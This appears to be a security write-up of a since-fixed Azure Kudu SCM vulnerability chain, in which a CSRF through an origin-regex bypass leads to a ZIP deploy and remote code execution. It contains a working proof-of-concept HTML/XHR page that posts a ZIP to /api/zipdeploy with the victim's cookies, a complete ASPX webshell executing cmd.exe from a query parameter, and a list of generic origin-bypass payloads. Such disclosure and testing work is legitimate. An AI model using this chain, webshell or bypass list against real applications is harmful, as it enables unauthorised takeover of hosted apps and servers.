# Azure Kudu SCM: CSRF via Origin Regex Bypass → ZIP Deploy → RCE

Azure Kudu SCM (App Service, Function Apps, Logic Apps) chained three weaknesses into RCE:

1. **SameSite=None session cookies** — sent on all cross-origin requests
2. **Origin header regex bypass** — `._.` hostname pattern bypasses regex
3. **ZIP deploy endpoint accepting `text/plain`** — no CORS preflight triggered

**Fixed December 2022:** origin regex tightened, SCM session cookie `SameSite` changed to `Lax`.

## Component 2: Origin Regex Bypass

| Attempt | Result |
|---|---|
| `https://<app>.scm.azurewebsites.net.attacker.com` | Rejected |
| `https://attacker.<app>.scm.azurewebsites.net` | Rejected |
| `http://<app>.scm.azurewebsites.net` | Rejected |
| `https://<app>.scm.azurewebsites.net._.attacker.com./` | **Accepted** |

`._.` breaks regex. `_` is valid subdomain character → wildcard DNS `*.attacker.com` resolves the bypass domain.

**General origin bypass patterns:**
- `<trusted-domain>._.<attacker>.com./`
- `<trusted-domain>!<attacker>.com`
- `<trusted-domain>$<attacker>.com`
- `<trusted-domain>*<attacker>.com`
- `<trusted-domain>+<attacker>.com`
- `<trusted-domain>~<attacker>.com`
- `<trusted-domain>%0d%0a.<attacker>.com` (CRLF attempt)

## Component 3: ZIP Deploy Endpoint

`POST /api/zipdeploy` deploys ZIP contents to app root (`D:\home\site\wwwroot`):
- Accepts `text/plain` — no CORS preflight
- No `X-Requested-With` or `If-Match` enforcement
- No CSRF token required

## Full Attack Chain

**Setup:**
1. Register domain, add wildcard DNS: `*.attacker.com → attacker-server-IP`
2. Obtain TLS cert for `*.attacker.com`
3. Prepare ZIP containing ASPX webshell
4. Host CSRF page at `https://victim.scm.azurewebsites.net._.attacker.com./`

**XHR PoC:**

```html
<html>
<body>
<script>history.pushState('', '', '/')</script>
<script>
function authScm() {
  window.open('https://victim.scm.azurewebsites.net/', '_blank');
  setTimeout(function() { submitRequest(); }, 4000);
}

function submitRequest() {
  var xhr = new XMLHttpRequest();
  xhr.open("POST", "https://victim.scm.azurewebsites.net/api/zipdeploy/?isAsync=true", true);
  xhr.setRequestHeader("Content-Type", "text/plain");
  xhr.withCredentials = true;
  var body = "<ZIP_BINARY_CONTENT>";
  var aBody = new Uint8Array(body.length);
  for (var i = 0; i < aBody.length; i++)
    aBody[i] = body.charCodeAt(i);
  xhr.send(new Blob([aBody]));
}

authScm();
</script>
</body>
</html>
```

**ASPX webshell:**

```aspx
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<%
  string cmd = Request.QueryString["cmd"];
  Process p = new Process();
  p.StartInfo.FileName = "cmd.exe";
  p.StartInfo.Arguments = "/c " + cmd;
  p.StartInfo.UseShellExecute = false;
  p.StartInfo.RedirectStandardOutput = true;
  p.Start();
  Response.Write("<pre>" + p.StandardOutput.ReadToEnd() + "</pre>");
%>
```

Access: `https://victim.azurewebsites.net/shell.aspx?cmd=whoami`

## CSRF Conditions Summary

| Condition | Status |
|---|---|
| SameSite=None cookies | Present |
| CSRF token | Absent |
| Custom header enforcement | Absent |
| CORS preflight | Not triggered (`text/plain`) |
| Origin validation | Bypassable (`._.` pattern) |

## Testing Azure SCM and Similar

1. Check `SameSite` attribute — `None` = cross-origin cookie delivery
2. Enumerate SCM endpoints — `*.scm.azurewebsites.net` enabled by default, often overlooked
3. Test origin bypass patterns — `._.`, special chars, schema changes, CRLF
4. Find simple-MIME state-changing endpoints — `text/plain`, `multipart/form-data`, `application/x-www-form-urlencoded` bypass CORS preflight
5. Verify custom header enforcement — many servers advertise but don't validate server-side
